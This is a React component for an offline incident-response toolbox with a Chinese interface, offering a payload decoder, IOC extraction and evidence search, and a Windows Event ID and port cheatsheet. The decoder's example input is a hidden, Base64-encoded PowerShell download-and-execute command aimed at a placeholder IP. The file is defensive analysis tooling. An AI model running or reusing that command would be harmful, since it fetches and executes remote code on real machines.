import React, { useEffect, useMemo, useState } from 'react';
import {
  BookOpen,
  Check,
  Code2,
  Copy,
  Crosshair,
  Radar,
  Search,
  Sparkles,
  X,
} from 'lucide-react';
import type { ADSnapshot } from '../types/snapshot';
import type { HostTriageSnapshot } from '../types/triage';
import {
  AD_PORTS_CHEATSHEET,
  extractIOCs,
  huntAcrossAllEvidence,
  smartDecodePayload,
  WINDOWS_EVENT_CHEATSHEET,
} from '../engine/irUtils';

export type ToolboxTab = 'decoder' | 'ioc' | 'cheatsheet';

interface IRToolboxDrawerProps {
  open: boolean;
  initialTab?: ToolboxTab;
  initialText?: string;
  adSnapshot: ADSnapshot | null;
  hosts: HostTriageSnapshot[];
  onClose: () => void;
}

export function IRToolboxDrawer({
  open,
  initialTab = 'decoder',
  initialText = '',
  adSnapshot,
  hosts,
  onClose,
}: IRToolboxDrawerProps) {
  const [tab, setTab] = useState<ToolboxTab>(initialTab);
  const [decodeInput, setDecodeInput] = useState('');
  const [iocInput, setIocInput] = useState('');
  const [huntQuery, setHuntQuery] = useState('');
  const [cheatQuery, setCheatQuery] = useState('');
  const [copiedId, setCopiedId] = useState<string | null>(null);

  useEffect(() => {
    if (!open) return;
    setTab(initialTab);
    if (initialText) {
      if (initialTab === 'decoder') setDecodeInput(initialText);
      if (initialTab === 'ioc') {
        setHuntQuery(initialText);
        if (!iocInput) setIocInput(initialText);
      }
    }
  }, [open, initialTab, initialText]);

  const decodedResults = useMemo(() => smartDecodePayload(decodeInput), [decodeInput]);
  const extracted = useMemo(() => extractIOCs(iocInput), [iocInput]);
  const huntHits = useMemo(
    () => huntAcrossAllEvidence(huntQuery, adSnapshot, hosts),
    [huntQuery, adSnapshot, hosts],
  );

  const filteredEvents = useMemo(() => {
    const q = cheatQuery.trim().toLowerCase();
    if (!q) return WINDOWS_EVENT_CHEATSHEET;
    return WINDOWS_EVENT_CHEATSHEET.filter((e) =>
      `${e.id} ${e.category} ${e.title} ${e.meaning}`.toLowerCase().includes(q),
    );
  }, [cheatQuery]);

  if (!open) return null;

  const copy = (id: string, val: string) => {
    navigator.clipboard?.writeText(val);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 1500);
  };

  return (
    <div className="fixed inset-0 z-50 flex justify-end bg-slate-950/60 backdrop-blur-[2px]">
      <div className="w-full max-w-[540px] h-full bg-[#0b1120] border-l border-slate-700/80 shadow-2xl flex flex-col overflow-hidden">
        {/* Header */}
        <div className="px-5 py-4 border-b border-slate-800 flex items-center justify-between bg-[#0e1628]">
          <div className="flex items-center gap-2.5">
            <div className="w-8 h-8 rounded-lg bg-cyan-500/15 border border-cyan-500/35 flex items-center justify-center text-cyan-300">
              <Sparkles className="w-4 h-4" />
            </div>
            <div>
              <h3 className="text-sm font-bold text-white">离线应急随身工具箱</h3>
              <p className="text-[11px] text-slate-400">
                载荷解码 · IOC 跨证据反查 · 关键 Event ID / 端口速查
              </p>
            </div>
          </div>
          <button
            onClick={onClose}
            className="p-1.5 rounded-lg hover:bg-slate-800 text-slate-400 hover:text-white cursor-pointer"
          >
            <X className="w-4 h-4" />
          </button>
        </div>

        {/* Tabs */}
        <div className="px-5 pt-3 pb-2 border-b border-slate-800/80 flex gap-1.5 bg-[#0b1120]">
          {[
            { id: 'decoder', label: '智能载荷解码', icon: Code2 },
            { id: 'ioc', label: 'IOC 提取与反查', icon: Radar },
            { id: 'cheatsheet', label: '离线速查手册', icon: BookOpen },
          ].map((t) => {
            const Icon = t.icon;
            const active = tab === t.id;
            return (
              <button
                key={t.id}
                onClick={() => setTab(t.id as ToolboxTab)}
                className={`flex-1 inline-flex items-center justify-center gap-1.5 py-2 px-2.5 rounded-lg text-xs font-medium transition cursor-pointer border ${
                  active
                    ? 'bg-cyan-500/15 text-cyan-200 border-cyan-500/40'
                    : 'bg-slate-900/70 text-slate-400 border-slate-800 hover:text-slate-200'
                }`}
              >
                <Icon className="w-3.5 h-3.5" />
                {t.label}
              </button>
            );
          })}
        </div>

        {/* Body */}
        <div className="flex-1 overflow-y-auto p-5 space-y-4 text-xs">
          {tab === 'decoder' && (
            <>
              <div className="space-y-2">
                <div className="flex items-center justify-between">
                  <label className="text-slate-300 font-semibold">
                    粘贴混淆命令 / Base64 / PowerShell -enc / Hex / URL
                  </label>
                  <button
                    onClick={() =>
                      setDecodeInput(
                        'powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADIAMwA6ADgAMAA4ADAALwB1AHAAZABhAHQAZQAuAHAAcwAxACcAKQA=',
                      )
                    }
                    className="text-[11px] text-cyan-400 hover:text-cyan-300 cursor-pointer"
                  >
                    填入示例
                  </button>
                </div>
                <textarea
                  rows={5}
                  value={decodeInput}
                  onChange={(e) => setDecodeInput(e.target.value)}
                  placeholder="直接粘贴整条 powershell.exe -enc ... 命令或编码字符串，将自动识别 UTF-16LE / UTF-8 / Gzip+Base64 / URL / Hex..."
                  className="w-full p-3 rounded-xl bg-slate-900 border border-slate-700/80 font-mono text-xs text-slate-100 placeholder:text-slate-500 focus:outline-none focus:border-cyan-500"
                />
              </div>

              {decodedResults.length === 0 ? (
                <div className="p-6 rounded-xl bg-slate-900/60 border border-slate-800 text-center text-slate-500">
                  {decodeInput.trim()
                    ? '未识别到常见可解码载荷（支持 PowerShell -enc、Base64、Gzip+Base64、URL、Hex、\\uXXXX）。'
                    : '输入混淆载荷后自动实时解码。'}
                </div>
              ) : (
                <div className="space-y-3">
                  {decodedResults.map((res, idx) => {
                    const iocsInDecoded = extractIOCs(res.output);
                    const flatIps = [...iocsInDecoded.publicIps, ...iocsInDecoded.privateIps];
                    return (
                      <div
                        key={idx}
                        className="rounded-xl bg-emerald-950/20 border border-emerald-500/35 p-4 space-y-2.5"
                      >
                        <div className="flex items-center justify-between">
                          <span className="font-semibold text-emerald-300">
                            {res.method}
                          </span>
                          <button
                            onClick={() => copy(`dec_${idx}`, res.output)}
                            className="inline-flex items-center gap-1 px-2 py-1 rounded bg-slate-800 hover:bg-slate-700 text-slate-200 cursor-pointer"
                          >
                            {copiedId === `dec_${idx}` ? (
                              <Check className="w-3 h-3 text-emerald-400" />
                            ) : (
                              <Copy className="w-3 h-3" />
                            )}
                            复制结果
                          </button>
                        </div>
                        <pre className="p-3 rounded-lg bg-[#070b13] border border-slate-800 font-mono text-xs text-cyan-200 whitespace-pre-wrap break-all">
                          {res.output}
                        </pre>
                        {flatIps.length > 0 && (
                          <div className="flex flex-wrap items-center gap-1.5 pt-1">
                            <span className="text-[11px] text-slate-400">发现 IP：</span>
                            {flatIps.map((ip) => (
                              <button
                                key={ip}
                                onClick={() => {
                                  setHuntQuery(ip);
                                  setTab('ioc');
                                }}
                                className="inline-flex items-center gap-1 px-2 py-0.5 rounded bg-rose-500/15 border border-rose-500/35 text-rose-300 font-mono text-[11px] hover:bg-rose-500/25 cursor-pointer"
                              >
                                <Crosshair className="w-3 h-3" />
                                跨证据反查 {ip}
                              </button>
                            ))}
                          </div>
                        )}
                      </div>
                    );
                  })}
                </div>
              )}
            </>
          )}

          {tab === 'ioc' && (
            <>
              {/* Cross-Evidence Instant Hunter */}
              <div className="rounded-xl bg-slate-900/80 border border-cyan-500/30 p-4 space-y-3">
                <div className="flex items-center justify-between">
                  <span className="font-semibold text-cyan-300 flex items-center gap-1.5">
                    <Crosshair className="w-4 h-4" />
                    跨全部已导入证据全局反查
                  </span>
                  <span className="text-[11px] text-slate-400">
                    覆盖：{adSnapshot ? `1 个 AD 域` : '无 AD'} · {hosts.length} 台主机
                  </span>
                </div>
                <div className="relative">
                  <Search className="w-3.5 h-3.5 text-slate-500 absolute left-3 top-1/2 -translate-y-1/2" />
                  <input
                    type="text"
                    value={huntQuery}
                    onChange={(e) => setHuntQuery(e.target.value)}
                    placeholder="输入 IP / 账号 / 进程名 / 文件名 / 域名 (如 198.51.100.23 或 svc_jenkins_cd)..."
                    className="w-full pl-8 pr-3 py-2 rounded-lg bg-[#070b13] border border-slate-700 text-xs text-white placeholder:text-slate-500 focus:outline-none focus:border-cyan-500"
                  />
                </div>
                {huntQuery.trim() && (
                  <div className="space-y-2 max-h-60 overflow-y-auto">
                    <div className="text-[11px] text-slate-400">
                      共命中 <strong className="text-cyan-300">{huntHits.length}</strong> 条跨源线索
                    </div>
                    {huntHits.length === 0 ? (
                      <div className="text-slate-500 py-2">当前已导入的 AD 快照与主机取证包中未命中该 IOC。</div>
                    ) : (
                      huntHits.map((hit, i) => (
                        <div
                          key={i}
                          className="p-2.5 rounded-lg bg-[#090e1a] border border-slate-800 space-y-1"
                        >
                          <div className="flex items-center justify-between gap-2">
                            <span
                              className={`px-1.5 py-0.5 rounded text-[10px] font-semibold ${
                                hit.module === 'AD'
                                  ? 'bg-purple-500/20 text-purple-300'
                                  : 'bg-cyan-500/20 text-cyan-300'
                              }`}
                            >
                              {hit.source}
                            </span>
                            <span className="text-[11px] text-slate-400 truncate">
                              {hit.location}
                            </span>
                          </div>
                          <div className="font-mono text-[11px] text-slate-200 break-all">
                            {hit.snippet}
                          </div>
                        </div>
                      ))
                    )}
                  </div>
                )}
              </div>

              {/* Bulk IOC Extractor */}
              <div className="space-y-2">
                <label className="text-slate-300 font-semibold block">
                  批量文本 IOC 自动提取（支持自动还原 hxxp / [.] 脱敏）
                </label>
                <textarea
                  rows={4}
                  value={iocInput}
                  onChange={(e) => setIocInput(e.target.value)}
                  placeholder="粘贴任意杂乱告警、邮件、日志或威胁情报，自动提取去重公网 IP / 内网 IP / URL / 域名 / Hash..."
                  className="w-full p-3 rounded-xl bg-slate-900 border border-slate-700/80 font-mono text-xs text-slate-100 placeholder:text-slate-500 focus:outline-none focus:border-cyan-500"
                />
              </div>

              {iocInput.trim() && (
                <div className="space-y-3">
                  {[
                    { title: '公网 IP', list: extracted.publicIps, cls: 'bg-rose-500/15 text-rose-300 border-rose-500/35' },
                    { title: '内网 IP', list: extracted.privateIps, cls: 'bg-cyan-500/15 text-cyan-300 border-cyan-500/35' },
                    { title: 'URL', list: extracted.urls, cls: 'bg-orange-500/15 text-orange-300 border-orange-500/35' },
                    { title: '域名', list: extracted.domains, cls: 'bg-amber-500/15 text-amber-300 border-amber-500/35' },
                    { title: '文件哈希 (MD5/SHA1/SHA256)', list: extracted.hashes, cls: 'bg-purple-500/15 text-purple-300 border-purple-500/35' },
                  ].map(
                    (grp) =>
                      grp.list.length > 0 && (
                        <div key={grp.title} className="space-y-1.5">
                          <div className="flex items-center justify-between text-slate-400">
                            <span>
                              {grp.title} ({grp.list.length})
                            </span>
                            <button
                              onClick={() => copy(grp.title, grp.list.join('\n'))}
                              className="text-cyan-400 hover:text-cyan-300 cursor-pointer"
                            >
                              {copiedId === grp.title ? '已复制' : '复制全部'}
                            </button>
                          </div>
                          <div className="flex flex-wrap gap-1.5">
                            {grp.list.map((val) => (
                              <button
                                key={val}
                                onClick={() => setHuntQuery(val)}
                                title="点击立即跨全部证据反查"
                                className={`px-2 py-0.5 rounded border font-mono text-[11px] cursor-pointer hover:opacity-90 break-all text-left ${grp.cls}`}
                              >
                                {val}
                              </button>
                            ))}
                          </div>
                        </div>
                      ),
                  )}
                </div>
              )}
            </>
          )}

          {tab === 'cheatsheet' && (
            <div className="space-y-5">
              <div className="relative">
                <Search className="w-3.5 h-3.5 text-slate-500 absolute left-3 top-1/2 -translate-y-1/2" />
                <input
                  type="text"
                  value={cheatQuery}
                  onChange={(e) => setCheatQuery(e.target.value)}
                  placeholder="快速检索 Windows Event ID（如 4723 / 4725 / 1102 / DCSync）..."
                  className="w-full pl-8 pr-3 py-2 rounded-lg bg-slate-900 border border-slate-700 text-xs text-white placeholder:text-slate-500 focus:outline-none focus:border-cyan-500"
                />
              </div>

              <div className="space-y-2">
                <div className="font-semibold text-slate-200">高频 Windows 安全事件 ID 速查</div>
                <div className="divide-y divide-slate-800/70 rounded-xl border border-slate-800 bg-slate-900/60 overflow-hidden">
                  {filteredEvents.map((e) => (
                    <div key={e.id} className="p-3 space-y-1">
                      <div className="flex items-center gap-2">
                        <span className="font-mono font-bold text-cyan-300 bg-cyan-500/15 px-2 py-0.5 rounded">
                          {e.id}
                        </span>
                        <span className="text-[10px] px-1.5 py-0.5 rounded bg-slate-800 text-slate-400">
                          {e.category}
                        </span>
                        <span className="font-semibold text-slate-100">{e.title}</span>
                      </div>
                      <p className="text-slate-400 leading-relaxed">{e.meaning}</p>
                    </div>
                  ))}
                </div>
              </div>

              <div className="space-y-2">
                <div className="font-semibold text-slate-200">域渗透与内网横向重点监控端口</div>
                <div className="divide-y divide-slate-800/70 rounded-xl border border-slate-800 bg-slate-900/60 overflow-hidden">
                  {AD_PORTS_CHEATSHEET.map((p) => (
                    <div key={p.port} className="p-3 flex items-start justify-between gap-3">
                      <div className="shrink-0">
                        <div className="font-mono font-bold text-amber-300">{p.port}</div>
                        <div className="text-[10px] text-slate-500">{p.proto}</div>
                      </div>
                      <div className="text-slate-300 text-right leading-relaxed">{p.risk}</div>
                    </div>
                  ))}
                </div>
              </div>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
